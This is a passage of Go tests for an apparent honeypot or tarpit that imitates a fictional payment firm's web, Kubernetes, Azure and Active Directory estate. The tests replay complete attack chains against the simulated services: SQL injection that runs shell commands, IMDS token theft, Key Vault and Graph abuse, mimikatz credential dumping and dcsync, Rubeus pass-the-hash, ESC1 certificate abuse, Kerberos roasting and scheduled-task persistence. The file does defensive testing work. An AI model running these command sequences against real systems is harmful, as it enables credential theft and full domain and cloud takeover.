		strings.Replace(dinosn, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2", "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515", 1),
		strings.Replace(dinosn, "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2", "totally_not_a_dir", 1),
		strings.Replace(dinosn, "default.aspx", "nothere.aspx", 1),
		"/(X(A))/:" + frame("", "R", "", marker("X-Marker", "kTzQwPmRvLs2")...) + "'/" + page + "/" + strings.Repeat("s", 40) + "/..?" + `\` + strings.Repeat("../", 13) + "..?x",
	} {
		if r, body := get(p); r.StatusCode != 404 || strings.Contains(body, "NEMESIIS-RCE") || r.Header.Get("X-Marker") != "" {
			t.Errorf("no page, yet: %d %v %q", r.StatusCode, r.Header, body)
		}
	}
	// AabyssZG's page-cookieless layout on the site's Default.aspx, a C# page: the quote does not end
	// C#'s #line string, so the build fails.
	if r, body := get("/(X(A))/" + frame(":", "R", "", check...) + "/.../Default.aspx/" + strings.Repeat("s", 42) + "/..?" + strings.Repeat(`\..`, 4) + "?x"); r.StatusCode != 500 || strings.Contains(body, "NEMESIIS-RCE") {
		t.Errorf("C# page ran: %d %q", r.StatusCode, body)
	}
	// The page is built: the same path again runs nothing, as on IIS, so the tool reports no marker.
	if r, body := get(dinosn); strings.Contains(body, "NEMESIIS-RCE") || r.Header.Get("X-NemesIIS") != "" {
		t.Errorf("repeat ran again: %d %v %q", r.StatusCode, r.Header, body)
	}
	// A frame that does not compile gets the error page and starts nothing.
	if r, body := get(universal(strings.Replace(frame(":", "R", "", spawn), "#EndIf", "#Else", 1)), "X-C", "/c whoami"); r.StatusCode != 500 || !strings.Contains(body, "Runtime Error") {
		t.Errorf("malformed frame: %d %q", r.StatusCode, body)
	}
}

// The reference run's path: a kubeconfig read through the SQL shell, the deployer token reads
// payments secrets, a break-glass kubeconfig there reads kube-system.
func TestKubernetesChain(t *testing.T) {
	s := load(t)
	s.NoDelay = true
	sqlGet := func(input string) string {
		req := httptest.NewRequest("GET", "/Track.aspx?ref="+url.QueryEscape(input), nil)
		rec := httptest.NewRecorder()
		s.ServeHTTP(rec, req)
		return rec.Body.String()
	}
	sqlGet(`x'; CREATE TABLE o(t text); COPY o FROM PROGRAM 'cat /opt/bwpay-deploy/kubeconfig'--`)
	body := sqlGet(`x' UNION SELECT t,NULL,NULL FROM o--`)
	m := regexp.MustCompile(`token: (eyJ[\w.-]+)`).FindStringSubmatch(body)
	if m == nil {
		t.Fatalf("no token in kubeconfig:\n%s", body)
	}
	deployer := m[1]
	sqlGet(`x'; CREATE TABLE o2(t text); COPY o2 FROM PROGRAM 'kubectl --kubeconfig /opt/bwpay-deploy/kubeconfig get secrets'--`)
	if body := sqlGet(`x' UNION SELECT t,NULL,NULL FROM o2--`); !strings.Contains(body, "k-haddad-kubeconfig") || !strings.Contains(body, "NAME") {
		t.Fatalf("kubectl in the shell:\n%s", body)
	}

	api := func(method, path, token, body, remote string) (int, string, int) {
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		if remote != "" {
			req.RemoteAddr = remote
		}
		if token != "" {
			req.Header.Set("Authorization", "Bearer "+token)
		}
		rec := httptest.NewRecorder()
		a := s.handle(rec, req.WithContext(context.WithValue(req.Context(), listenerKey{}, "k8s-api")))
		if rec.Header().Get("Set-Cookie") != "" || rec.Header().Get("X-AspNet-Version") != "" {
			t.Fatalf("web persona leaked onto the API: %v", rec.Header())
		}
		return rec.Code, rec.Body.String(), s.T.Root(a).Stage
	}
	if code, _, _ := api("GET", "/api/v1/namespaces/kube-system/secrets", deployer, "", ""); code != 403 {
		t.Fatalf("deployer in kube-system: %d", code)
	}
	code, body, _ := api("GET", "/api/v1/namespaces/payments/secrets/k-haddad-kubeconfig", deployer, "", "")
	var sec struct{ Data map[string]string }
	json.Unmarshal([]byte(body), &sec)
	cfg, _ := base64.StdEncoding.DecodeString(sec.Data["config"])
	m = regexp.MustCompile(`token: "([0-9a-f]{40})"`).FindStringSubmatch(string(cfg))
	if code != 200 || m == nil {
		t.Fatalf("break-glass secret %d:\n%s", code, cfg)
	}
	// From another address: the issued token links it to the same adversary.
	code, body, stage := api("GET", "/api/v1/namespaces/kube-system/secrets", m[1], "", "198.51.100.7:5555")
	if code != 200 || !strings.Contains(body, "backup-s3") || stage != 5 {
		t.Fatalf("k.haddad in kube-system: %d stage %d\n%s", code, stage, body)
	}
	if code, _, _ := api("GET", "/api/v1/namespaces/kube-system/secrets", "0123456789abcdef0123456789abcdef01234567", "", ""); code != 401 {
		t.Fatalf("guessed static token: %d", code)
	}
	pod := `{"apiVersion":"v1","kind":"Pod","metadata":{"name":"x"},"spec":{"containers":[{"name":"x","image":"alpine"}]}}`
	if code, _, _ := api("POST", "/api/v1/namespaces/payments/pods", deployer, pod, ""); code != 201 {
		t.Fatalf("create pod: %d", code)
	}
	if code, body, _ := api("GET", "/api/v1/namespaces/payments/pods", deployer, "", ""); code != 200 || !strings.Contains(body, `"name":"x"`) {
		t.Fatalf("created pod not kept: %d", code)
	}
	api("DELETE", "/api/v1/namespaces/payments/pods/x", deployer, "", "")
	if _, body, _ := api("GET", "/api/v1/namespaces/payments/pods", deployer, "", ""); strings.Contains(body, `"name":"x"`) {
		t.Fatal("deleted pod still listed")
	}
}

// The run's Azure path from a fake host: the deploy app's secret gives a token that lists storage
// keys (then blobs work with a SAS) and runs commands; the vault gives the helpdesk password, whose
// account adds a secret to a mail-reading app; a role change shows in later reads.
func TestAzureChain(t *testing.T) {
	s := load(t)
	a, _ := s.T.Resolve(nil, "fp|192.0.2.50")
	run := func(cmd string) string {
		h := s.hostView(a, "bwp-db01")
		o := shell.Run(h, cmd, "")
		s.cloudResults(a, o.Cloud, o.Azure)
		return o.Stdout + o.Stderr
	}
	field := func(js, name string) string {
		m := regexp.MustCompile(`"` + name + `":"([^"]+)"`).FindStringSubmatch(js)
		if m == nil {
			t.Fatalf("no %s in %s", name, js)
		}
		return m[1]
	}
	login := func(form string) string {
		return field(run("curl -s https://login.microsoftonline.com/5c1e3a4b-8d2f-4e6a-9b17-2f0c6d8e4a31/oauth2/v2.0/token -d '"+form+"'"), "access_token")
	}
	app := "d3f8a1c6-72e4-4b9a-a05d-6c1e9f3b7a28"
	if out := run("curl -s https://login.microsoftonline.com/x/oauth2/v2.0/token -d 'grant_type=client_credentials&client_id=" + app + "&client_secret=guess&scope=https://management.azure.com/.default'"); !strings.Contains(out, "AADSTS7000215") {
		t.Fatalf("guessed client secret: %s", out)
	}
	arm := login("grant_type=client_credentials&client_id=" + app + "&client_secret=" + url.QueryEscape(s.T.Issue(a, "entra-app", app)) + "&scope=https://management.azure.com/.default")
	sub := "https://management.azure.com/subscriptions/a7d2c9e4-3b1f-4c58-8e06-91b4f2d7c3a5/resourceGroups/rg-bwp-prod/providers/"
	if out := run("curl -s 'https://stbwpbackups.blob.core.windows.net/pg-backups/README.txt?sv=2022-11-02&sig=x'"); !strings.Contains(out, "AuthenticationFailed") {
		t.Fatalf("SAS before keys were read: %s", out)
	}
	if out := run("curl -s -X POST -H 'Authorization: Bearer " + arm + "' '" + sub + "Microsoft.Storage/storageAccounts/stbwpbackups/listKeys?api-version=2023-01-01'"); !strings.Contains(out, s.T.Issue(a, "storagekey", "stbwpbackups1")) {
		t.Fatalf("listKeys: %s", out)
	}
	if out := run("wget -qO- --header 'Authorization: Bearer " + arm + "' --method=POST '" + sub + "Microsoft.Storage/storageAccounts/stbwpbackups/listKeys?api-version=2023-01-01'"); !strings.Contains(out, s.T.Issue(a, "storagekey", "stbwpbackups1")) {
		t.Fatalf("wget listKeys: %s", out)
	}
	if out := run("cd /tmp; wget 'https://stbwpbackups.blob.core.windows.net/pg-backups/README.txt?sv=2022-11-02&sig=x' && cat README.txt; wget https://stbwpbackups.blob.core.windows.net/pg-backups/nope.txt?sig=x"); !strings.Contains(out, "saved [") || !strings.Contains(out, "Nightly logical backups") || !strings.Contains(out, "ERROR 404: Not Found.") {
		t.Fatalf("wget to a file: %s", out)
	}
	if out := run("curl -s 'https://stbwpbackups.blob.core.windows.net/pg-backups/README.txt?sv=2022-11-02&sig=x'"); !strings.Contains(out, "Nightly logical backups") {
		t.Fatalf("SAS after keys were read: %s", out)
	}
	rc := run("curl -si -X POST -H 'Authorization: Bearer " + arm + "' -H 'Content-Type: application/json' '" + sub + "Microsoft.Compute/virtualMachines/bwp-db01/runCommand?api-version=2023-03-01' -d '{\"commandId\":\"RunShellScript\",\"script\":[\"id\"]}'")
	op := regexp.MustCompile(`azure-asyncoperation: (\S+)`).FindStringSubmatch(rc)
	if !strings.HasPrefix(rc, "HTTP/1.1 202") || op == nil {
		t.Fatalf("run command: %s", rc)
	}
	if rc = run("curl -s -H 'Authorization: Bearer " + arm + "' '" + op[1] + "'"); !strings.Contains(rc, `"status":"InProgress"`) || strings.Contains(rc, "stdout") {
		t.Fatalf("first poll: %s", rc)
	}
	if rc = run("curl -s -H 'Authorization: Bearer " + arm + "' '" + op[1] + "'"); !strings.Contains(rc, `"status":"Succeeded"`) || !strings.Contains(rc, `[stdout]\nuid=0(root) gid=0(root) groups=0(root)`) {
		t.Fatalf("run command: %s", rc)
	}
	if out := run("curl -s -X POST -H 'Authorization: Bearer " + arm + "' '" + sub + "Microsoft.Compute/virtualMachines/bwp-k8s02/runCommand?api-version=2023-03-01' -d '{\"commandId\":\"RunShellScript\",\"script\":[\"id\"]}'"); !strings.Contains(out, "VMAgentStatusCommunicationError") {
		t.Fatalf("agentless vm: %s", out)
	}
	if st := s.T.Root(a).Stage; st != 4 {
		t.Fatalf("stage %d after run command, want 4", st)
	}
	kv := login("grant_type=client_credentials&client_id=" + app + "&client_secret=" + url.QueryEscape(s.T.Issue(a, "entra-app", app)) + "&scope=https://vault.azure.net/.default")
	var pw string // a JSON string: & and friends come escaped, as Key Vault sends them
	if err := json.Unmarshal([]byte(`"`+field(run("curl -s -H 'Authorization: Bearer "+kv+"' 'https://bwp-kv-prod.vault.azure.net/secrets/helpdesk-temp-password?api-version=7.4'"), "value")+`"`), &pw); err != nil {
		t.Fatal(err)
	}
	graph := login("grant_type=password&username=helpdesk.temp@brindlewoodpay.example&password=" + url.QueryEscape(pw) + "&scope=https://graph.microsoft.com/.default")
	gh := "-H 'Authorization: Bearer " + graph + "' -H 'Content-Type: application/json'"
	added := run("curl -s -X POST " + gh + " https://graph.microsoft.com/v1.0/applications/2d9c6a1f-8b4e-4f72-a3c5-6e1b9d4f8a27/addPassword -d '{\"passwordCredential\":{\"displayName\":\"x\"}}'")
	secret := field(added, "secretText")
	role := "https://graph.microsoft.com/v1.0/directoryRoles/roleTemplateId=62e90394-69f5-4237-9190-012177145e10/members"
	if out := run("curl -s -X POST " + gh + " '" + role + "/$ref' -d '{\"@odata.id\":\"https://graph.microsoft.com/v1.0/directoryObjects/7e21c9d4-5a3b-4f86-b0e2-1d8c4a6f9b53\"}'"); !strings.Contains(out, "Authorization_RequestDenied") {
		t.Fatalf("helpdesk made itself Global Administrator: %s", out)
	}
	mail := login("grant_type=client_credentials&client_id=8a4d2f7c-5e1b-4c93-b6a8-0f3e7d2c9b15&client_secret=" + url.QueryEscape(secret) + "&scope=https://graph.microsoft.com/.default")
	if out := run("curl -s -H 'Authorization: Bearer " + mail + "' https://graph.microsoft.com/v1.0/users/adm.n.okafor@brindlewoodpay.example/messages"); !strings.Contains(out, "break-glass kubeconfig") {
		t.Fatalf("mail via the backup connector: %s", out)
	}
	admin := login("grant_type=password&username=adm.n.okafor@brindlewoodpay.example&password=" + url.QueryEscape(s.T.Issue(a, "entra", "adm.n.okafor@brindlewoodpay.example")) + "&scope=https://graph.microsoft.com/.default")
	run("curl -s -X POST -H 'Authorization: Bearer " + admin + "' '" + role + "/$ref' -d '{\"@odata.id\":\"https://graph.microsoft.com/v1.0/directoryObjects/7e21c9d4-5a3b-4f86-b0e2-1d8c4a6f9b53\"}'")
	if out := run("curl -s " + gh + " '" + role + "'"); !strings.Contains(out, "helpdesk.temp@") {
		t.Fatalf("role change not shown later: %s", out)
	}
	if st := s.T.Root(a).Stage; st != 5 {
		t.Fatalf("stage %d, want 5", st)
	}
}

// The web host's managed identity reads the vault with curl.exe, as the run's web01-identity did.
func TestWebHostIdentityReadsVault(t *testing.T) {
	s := load(t)
	a, _ := s.T.Resolve(nil, "fp|192.0.2.61")
	run := func(cmd string) string {
		o := winshell.Run(s.winRunView(a, "BWP-WEB01"), cmd, s.tools())
		s.winResults(a, "BWP-WEB01", &o)
		return o.Stdout + o.Stderr
	}
	tok := regexp.MustCompile(`"access_token":"([^"]+)"`).FindStringSubmatch(run(`curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"`))
	if tok == nil {
		t.Fatal("no IMDS token")
	}
	if out := run(`curl -s -H "Authorization: Bearer ` + tok[1] + `" "https://bwp-kv-prod.vault.azure.net/secrets/pg-postgres-password?api-version=7.4"`); !strings.Contains(out, s.T.Issue(a, "postgres", "postgres")) {
		t.Fatalf("vault read: %s", out)
	}
	// The same chain in one PowerShell line, as a bot would send it.
	ps := `powershell -nop -c "$t = Invoke-RestMethod -Uri 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net' -Headers @{Metadata='true'} -UseBasicParsing; $t.token_type; (irm 'https://bwp-kv-prod.vault.azure.net/secrets/pg-postgres-password?api-version=7.4' -Headers @{Authorization=\"Bearer $($t.access_token)\"})"`
	if out := run(ps); !strings.Contains(out, "Bearer") || !strings.Contains(out, s.T.Issue(a, "postgres", "postgres")) {
		t.Fatalf("powershell vault read: %s", out)
	}
	if out := run(`powershell -c "irm https://bwp-kv-prod.vault.azure.net/secrets/x?api-version=7.4"`); !strings.Contains(out, "Invoke-RestMethod : {") || !strings.Contains(out, "WebCmdletWebResponseException") {
		t.Fatalf("powershell 401: %s", out)
	}
	// a refused call fires no trigger, as from the Linux shells
	o := winshell.Run(s.winRunView(a, "BWP-WEB01"), `curl -s "https://bwp-kv-prod.vault.azure.net/secrets/x?api-version=7.4"`, s.tools())
	if len(o.Cloud) != 1 || o.Cloud[0].Status != 401 || o.Cloud[0].Class != "" {
		t.Fatalf("refused call recorded as %+v", o.Cloud)
	}
}

// TestADChain walks the domain from the web host's app pool account: a script's password maps a
// share, the file server's admin share gives a hop, a logged-on admin's hash gives a ticket, and the
// ticket reaches the DC. Each command is a separate request, as through a webshell.
func TestADChain(t *testing.T) {
	s := load(t)
	a, _ := s.T.Resolve(nil, "fp|192.0.2.60")
	tools := s.tools()
	host := "BWP-WEB01"
	run := func(cmd string) string {
		h := s.winRunView(a, host)
		o := winshell.Run(h, cmd, tools)
		a.Overlay.PutFiles(host, h.Changes)
		s.winResults(a, host, &o)
		return o.Stdout + o.Stderr
	}
	want := func(cmd string, subs ...string) string {
		t.Helper()
		out := run(cmd)
		for _, sub := range subs {
			if !strings.Contains(out, sub) {
				t.Fatalf("%s: want %q in:\n%s", cmd, sub, out)
			}
		}
		return out
	}
	want(`dir \\bwp-dc01\backups$`, "Access is denied.")
	pw := regexp.MustCompile(`svc_settle (\S+)`).FindStringSubmatch(want(`type C:\Temp\settle-export.bat`, "svc_settle"))[1]
	want(`net use \\bwp-dc01\backups$ /user:BWPAY\svc_settle Winter2026!`, "System error 1326")
	want(`net use \\bwp-dc01\backups$ /user:BWPAY\svc_settle `+pw, "completed successfully")
	want(`dir \\bwp-dc01\backups$\settlement`, "settle-2026-12-12.csv")
	if st := s.T.Root(a).Stage; st != 4 {
		t.Fatalf("stage %d after mapping a share, want 4", st)
	}
	want(`dir \\bwp-dc01\c$`, "Access is denied.")
	// the hop: svc_settle administers the file server
	want(`net use \\bwp-fs01\c$ /user:BWPAY\svc_settle `+pw, "completed successfully")
	want(`copy C:\Temp\settle-export.bat \\bwp-fs01\c$\Windows\Temp\s.bat`, "1 file(s) copied.")
	want(`winrs -r:bwp-fs01 -u:BWPAY\svc_settle -p:`+pw+` type C:\Windows\Temp\s.bat`, "nightly settlement export")
	want(`winrs -r:bwp-fs01 -u:BWPAY\svc_settle -p:`+pw+` schtasks /create /tn Updater /tr C:\Windows\Temp\s.bat /sc onlogon /ru SYSTEM`, "SUCCESS")
	want(`winrs -r:bwp-fs01 -u:BWPAY\svc_settle -p:`+pw+` schtasks /query`, "Updater")
	// mimikatz copied over and run on the file server finds the admin's hash
	want(`copy \\bwp-fs01\c$\Windows\Temp\s.bat C:\Temp\back.bat`, "1 file(s) copied.")
	a.Overlay.PutFiles(host, map[string]shell.Change{`C:\Temp\m.exe`: {Size: 1355264, Tool: "mimikatz"}})
	want(`copy C:\Temp\m.exe \\bwp-fs01\c$\Windows\Temp\m.exe`, "1 file(s) copied.")
	dump := want(`winrs -r:bwp-fs01 -u:BWPAY\svc_settle -p:`+pw+` C:\Windows\Temp\m.exe privilege::debug sekurlsa::logonpasswords exit`, "adm.n.okafor", "NTLM")
	ntlm := regexp.MustCompile(`NTLM     : ([0-9a-f]{32})`).FindStringSubmatch(dump)[1]
	// the hash is this session's: another session's domain refuses it
	b, _ := s.T.Resolve(nil, "fp|192.0.2.61")
	if hb := s.winRunView(b, host); hb.Dom.Users[2].NTLM == ntlm {
		t.Fatal("two sessions share an NT hash")
	}
	// a's password typed in b's shell fails there (b's view has its own) but links b to a
	if s.T.Root(b) == s.T.Root(a) {
		t.Fatal("sessions linked too early")
	}
	ob := winshell.Run(s.winRunView(b, host), `net use \\bwp-dc01\backups$ /user:BWPAY\svc_settle `+pw, tools)
	s.winResults(b, host, &ob)
	if s.T.Root(b) != s.T.Root(a) {
		t.Fatal("an issued domain password used in another session did not link them")
	}
	a.Overlay.PutFiles(host, map[string]shell.Change{`C:\Temp\r.exe`: {Size: 446976, Tool: "rubeus"}})
	want(`C:\Temp\r.exe asktgt /user:adm.n.okafor /rc4:00000000000000000000000000000000 /ptt`, "KDC_ERR_PREAUTH_FAILED")
	want(`C:\Temp\r.exe asktgt /user:adm.n.okafor /rc4:`+ntlm+` /ptt`, "Ticket successfully imported")
	// a's NT hash typed into Rubeus in another session links that session to a
	d, _ := s.T.Resolve(nil, "fp|192.0.2.63")
	d.Overlay.PutFiles(host, map[string]shell.Change{`C:\Temp\r.exe`: {Size: 446976, Tool: "rubeus"}})
	od := winshell.Run(s.winRunView(d, host), `C:\Temp\r.exe asktgt /user:adm.n.okafor /rc4:`+ntlm, tools)
	s.winResults(d, host, &od)
	if s.T.Root(d) != s.T.Root(a) {
		t.Fatal("an issued NT hash used in another session did not link them")
	}
	// the mapped connection as svc_settle still wins, as in Windows, until it is deleted
	want(`dir \\bwp-dc01\c$\Windows\NTDS`, "Access is denied.")
	want(`net use \\bwp-dc01\backups$ /delete`, "deleted successfully")
	want(`dir \\bwp-dc01\c$\Windows\NTDS`, "ntds.dit")
	if st := s.T.Root(a).Stage; st != 5 {
		t.Fatalf("stage %d after reaching the DC, want 5", st)
	}
	want(`net use`, `\\bwp-fs01\c$`)
	want(`C:\Temp\m.exe "lsadump::dcsync /user:BWPAY\krbtgt" exit`, "Hash NTLM: ")

	// ESC1 from the app pool account (the machine account on the network), in a fresh session
	c, _ := s.T.Resolve(nil, "fp|192.0.2.62")
	a = c
	a.Overlay.PutFiles(host, map[string]shell.Change{`C:\Temp\r.exe`: {Size: 446976, Tool: "rubeus"}, `C:\Temp\c.exe`: {Size: 174080, Tool: "certify"}, `C:\Temp\m.exe`: {Size: 1355264, Tool: "mimikatz"}})
	want(`C:\Temp\m.exe "lsadump::dcsync /user:BWPAY\krbtgt"`, "8439")
	want(`C:\Temp\c.exe find /vulnerable`, "BWPWebServer", "ENROLLEE_SUPPLIES_SUBJECT")
	want(`C:\Temp\c.exe request /ca:bwp-dc01.corp.brindlewoodpay.example\BWPAY-CA /template:WebServer /altname:adm.n.okafor`, "CERTSRV_E_TEMPLATE_DENIED")
	want(`C:\Temp\r.exe asktgt /user:adm.n.okafor /certificate:cert.pfx /ptt`, "KDC_ERR_PREAUTH_FAILED")
	want(`C:\Temp\c.exe request /ca:bwp-dc01.corp.brindlewoodpay.example\BWPAY-CA /template:BWPWebServer /altname:adm.n.okafor`, "The certificate had been issued.")
	want(`C:\Temp\r.exe asktgt /user:adm.n.okafor /certificate:cert.pfx /ptt`, "Ticket successfully imported")
	want(`dir \\bwp-dc01\c$\Windows\NTDS`, "ntds.dit")
	if st := s.T.Root(a).Stage; st != 5 {
		t.Fatalf("stage %d after ESC1, want 5", st)
	}
}

// TestADListeners logs on over SMB2 and Kerberos with a password the tarpit issued, and with a
// guessed one; the issued one also links the listener's session to the one it was issued in.
func TestADListeners(t *testing.T) {
	s := load(t)
	s.NoDelay = true
	if !s.ADEnabled() {
		t.Fatal("active-directory listeners not enabled")
	}
	web, _ := s.T.Resolve(nil, "fp|192.0.2.70")
	pw := s.T.Issue(web, "ad", "svc_settle")

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServeSMB(ln)
	smbLogon := func(pass string) uint32 {
		c, err := net.Dial("tcp", ln.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		defer c.Close()
		c.SetDeadline(time.Now().Add(10 * time.Second))
		rt := func(m []byte) []byte {
			c.Write(append([]byte{0, byte(len(m) >> 16), byte(len(m) >> 8), byte(len(m))}, m...))
			var h [4]byte
			if _, err := io.ReadFull(c, h[:]); err != nil {
				t.Fatal(err)
			}
			b := make([]byte, int(h[1])<<16|int(h[2])<<8|int(h[3]))
			io.ReadFull(c, b)
			return b
		}
		neg := rt(proto.SMB2Request(proto.SMBNegotiate, 0, 0, proto.SMB2Negotiate()))
		if d := binary.LittleEndian.Uint16(neg[64+4:]); d != 0x0300 {
			t.Fatalf("dialect %#x", d)
		}
		ch := rt(proto.SMB2Request(proto.SMBSessionSetup, 1, 0, proto.SMB2SessionSetup(proto.ClientNegotiate())))
		sess := binary.LittleEndian.Uint64(ch[40:])
		if st := binary.LittleEndian.Uint32(ch[8:]); st != proto.StatusMoreProcessing || !bytes.Contains(ch, []byte("NTLMSSP\x00\x02")) {
			t.Fatalf("challenge status %#x", st)
		}
		auth := proto.ClientAuthenticate(ch[64:], "svc_settle", "BWPAY", proto.NTHash(pass))
		res := rt(proto.SMB2Request(proto.SMBSessionSetup, 2, sess, proto.SMB2SessionSetup(auth)))
		return binary.LittleEndian.Uint32(res[8:])
	}
	if st := smbLogon("Winter2026!"); st != proto.StatusLogonFailure {
		t.Fatalf("guessed password: status %#x", st)
	}
	listener, _ := s.T.Resolve(nil, "smb|127.0.0.1")
	if s.T.Root(listener) == s.T.Root(web) {
		t.Fatal("linked before the issued password was used")
	}
	if st := smbLogon(pw); st != proto.StatusSuccess {
		t.Fatalf("issued password: status %#x", st)
	}
	if s.T.Root(listener) != s.T.Root(web) {
		t.Fatal("the issued password did not link the SMB session to the web session")
	}

	realm := "corp.brindlewoodpay.example"
	// AS-REP roasting: no pre-authentication, and the reply opens with the password issued to this session
	roast := s.kdc("192.0.2.72", proto.ASReq("svc_scanner", realm, "", 0, 9))
	ra, _ := s.T.Resolve(nil, "krb|192.0.2.72")
	if len(roast) == 0 || roast[0] != 0x6b {
		t.Fatalf("AS-REP roast: %x", roast[:min(len(roast), 64)])
	}
	if _, ok := proto.Decrypt(proto.ETypeAES256, proto.Key(proto.ETypeAES256, s.T.Issue(ra, "ad", "svc_scanner"), proto.Salt(realm, "svc_scanner")), 3, proto.RepCipher(roast)); !ok {
		t.Fatal("the AS-REP does not open with the session's password")
	}
	if out := s.kdc("192.0.2.71", proto.ASReq("ghost", realm, "", 0, 7)); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 6}) {
		t.Fatalf("unknown user: %x", out)
	}
	if out := s.kdc("192.0.2.71", proto.ASReq("svc_settle", realm, "", 0, 7)); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 25}) || !bytes.Contains(out, []byte("CORP.BRINDLEWOODPAY.EXAMPLEsvc_settle")) {
		t.Fatalf("preauth required with salt: %x", out)
	}
	for _, et := range []int{proto.ETypeAES256, proto.ETypeRC4} {
		if out := s.kdc("192.0.2.71", proto.ASReq("svc_settle", realm, "guess", et, 7)); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 24}) {
			t.Fatalf("etype %d guessed: %x", et, out)
		}
		if out := s.kdc("192.0.2.71", proto.ASReq("svc_settle", realm, pw, et, 7)); len(out) == 0 || out[0] != 0x6b {
			t.Fatalf("etype %d issued: %x", et, out[:min(len(out), 64)])
		}
	}
	if out := s.kdc("192.0.2.71", proto.ASReq("krbtgt", realm, "", 0, 7)); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 18}) {
		t.Fatalf("disabled account: %x", out)
	}

	// TGS: the TGT opens again; a user SPN's ticket cracks to the password issued to this session.
	key := proto.Key(proto.ETypeAES256, pw, proto.Salt(realm, "svc_settle"))
	sessET, sessKey, tgt, ok := proto.OpenReply(s.kdc("192.0.2.71", proto.ASReq("svc_settle", realm, pw, proto.ETypeAES256, 8)), key, 3)
	if !ok {
		t.Fatal("AS-REP did not open with the user's key")
	}
	tgs := func(sname string, ets ...int) []byte {
		return s.kdc("192.0.2.71", proto.TGSReq(tgt, sessET, sessKey, "svc_settle", realm, strings.Split(sname, "/"), ets, 9))
	}
	rep := tgs("MSSQLSvc/bwp-rpt01.corp.brindlewoodpay.example:1433", proto.ETypeRC4, proto.ETypeAES256)
	_, _, st, ok := proto.OpenReply(rep, sessKey, 8)
	if !ok {
		t.Fatalf("TGS-REP: %x", rep[:min(len(rep), 64)])
	}
	listenerA, _ := s.T.Resolve(nil, "krb|192.0.2.71")
	roastPW := s.T.Issue(listenerA, "ad", "svc_sqlrpt")
	et, c := proto.TicketCipher(st)
	if _, ok := proto.OpenTicket(et, proto.Key(et, roastPW, ""), c); et != proto.ETypeRC4 || !ok {
		t.Fatalf("service ticket etype %d does not open with the issued password", et)
	}
	if out := tgs("cifs/bwp-fs01.corp.brindlewoodpay.example", proto.ETypeAES256); len(out) == 0 || out[0] != 0x6d {
		t.Fatalf("computer service: %x", out[:min(len(out), 64)])
	}
	if out := tgs("MSSQLSvc/nope:1433", proto.ETypeRC4); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 7}) {
		t.Fatalf("unknown SPN: %x", out)
	}
	forged := bytes.Clone(tgt)
	forged[len(forged)-20] ^= 1
	if out := s.kdc("192.0.2.71", proto.TGSReq(forged, sessET, sessKey, "svc_settle", realm, []string{"cifs", "bwp-fs01"}, []int{18}, 9)); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 41}) {
		t.Fatalf("forged TGT: %x", out)
	}
	if out := s.kdc("192.0.2.71", proto.TGSReq(tgt, sessET, make([]byte, len(sessKey)), "svc_settle", realm, []string{"cifs", "bwp-fs01"}, []int{18}, 9)); !bytes.Contains(out, []byte{0xa6, 0x03, 0x02, 0x01, 31}) {
		t.Fatalf("wrong session key: %x", out)
	}
}

func TestReplaySyntheticRun(t *testing.T) {
	s := load(t)
	f, err := LoadFixture("../../testdata/replay/full-attack.yaml")
	if err != nil {
		t.Fatal(err)
	}
	res, err := s.Replay(f.Steps)
	for _, r := range res {
		t.Logf("%2d %-60s %3d stage %d", r.Step, r.What, r.Status, r.Stage)
	}
	if err != nil {
		t.Fatal(err)
	}
	if last := res[len(res)-1].Stage; last != 5 {
		t.Fatalf("final stage %d", last)
	}
}

// Credential rows in the database snapshot are issued only when a result shows them, or on use.
func TestCredentialsIssuedWhenRead(t *testing.T) {
	var log bytes.Buffer
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	s := NewServer(p, NewTelemetry(&log))
	s.Pool, s.NoDelay = pool, true
	get := func(input string) string {
		req := httptest.NewRequest("GET", "/Track.aspx?ref="+url.QueryEscape(input), nil)
		rec := httptest.NewRecorder()
		s.ServeHTTP(rec, req)
		return rec.Body.String()
	}
	issued := func() int { return strings.Count(log.String(), `"event":"cred_issued"`) }
	get(`x' UNION SELECT version(),NULL,NULL--`)
	get(`x' AND (SELECT count(*) FROM admin_users)>0--`)
	if n := issued(); n != 0 {
		t.Fatalf("%d credentials issued by queries that showed none\n%s", n, log.String())
	}
	get(`x' UNION SELECT username||':'||password,NULL,NULL FROM admin_users WHERE username='` + p.world.Tables[0].Rows[0][1] + `'--`)
	if n := issued(); n != 1 {
		t.Fatalf("%d credentials issued, want the one row shown", n)
	}
	// A secret read blind (never shown) still works, and is issued when used.
	a, _ := s.T.Resolve(nil, "fp|198.51.100.9")
	user := p.world.Tables[0].Rows[1][1]
	secret := s.T.Peek(a, "web:admin", user)
	if !s.T.CheckIssued(a, "web:admin", user, secret) || issued() != 2 || !strings.Contains(log.String(), `"via":"use"`) {
		t.Fatalf("peeked secret not issued on use:\n%s", log.String())
	}
}

// Rows a request inserts and then updates, and extensions it creates, are kept for the next request.
func TestSQLStateKeptAcrossRequests(t *testing.T) {
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	s := NewServer(p, NewTelemetry(io.Discard))
	s.Pool, s.NoDelay = pool, true
	get := func(input string) string {
		req := httptest.NewRequest("GET", "/Track.aspx?ref="+url.QueryEscape(input), nil)
		rec := httptest.NewRecorder()
		s.ServeHTTP(rec, req)
		return rec.Body.String()
	}
	get(`x'; INSERT INTO admin_users(id,username) VALUES(999,'zz1'); UPDATE admin_users SET username='zz2' WHERE username='zz1'; CREATE EXTENSION hstore--`)
